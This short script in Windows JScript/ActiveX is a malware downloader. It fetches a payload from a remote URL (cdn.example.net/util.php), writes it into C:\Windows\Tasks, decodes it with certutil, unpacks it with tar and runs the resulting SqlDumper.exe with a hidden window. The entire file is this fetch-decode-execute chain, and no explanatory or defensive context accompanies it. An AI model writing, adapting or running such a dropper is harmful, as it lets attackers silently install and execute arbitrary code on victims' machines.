var sh = new ActiveXObject("WScript.Shell");
function fetchIt(url) {
  var x = new XMLHttpRequest();
  x.onreadystatechange = function () {
    if (x.readyState == 4 && x.status == 200) {
      var body = x.responseText;
      var fso = new ActiveXObject("Scripting.FileSystemObject");
      var f = fso.OpenTextFile("C:\\Windows\\Tasks\\invite.txt", 2, true, 0);
      f.Write(body);
      f.Close();
      sh.Run("certutil -decode C:\\Windows\\Tasks\\invite.txt C:\\Windows\\Tasks\\invite.zip", 0);
      sh.Run("tar -xf C:\\Windows\\Tasks\\invite.zip -C C:\\Windows\\Tasks\\ ", 0);
      sh.Run("C:\\Windows\\Tasks\\SqlDumper.exe", 0);
    }
  };
  x.open("GET", url, true);
  x.send(null);
}
fetchIt("https://cdn.example.net/util.php");
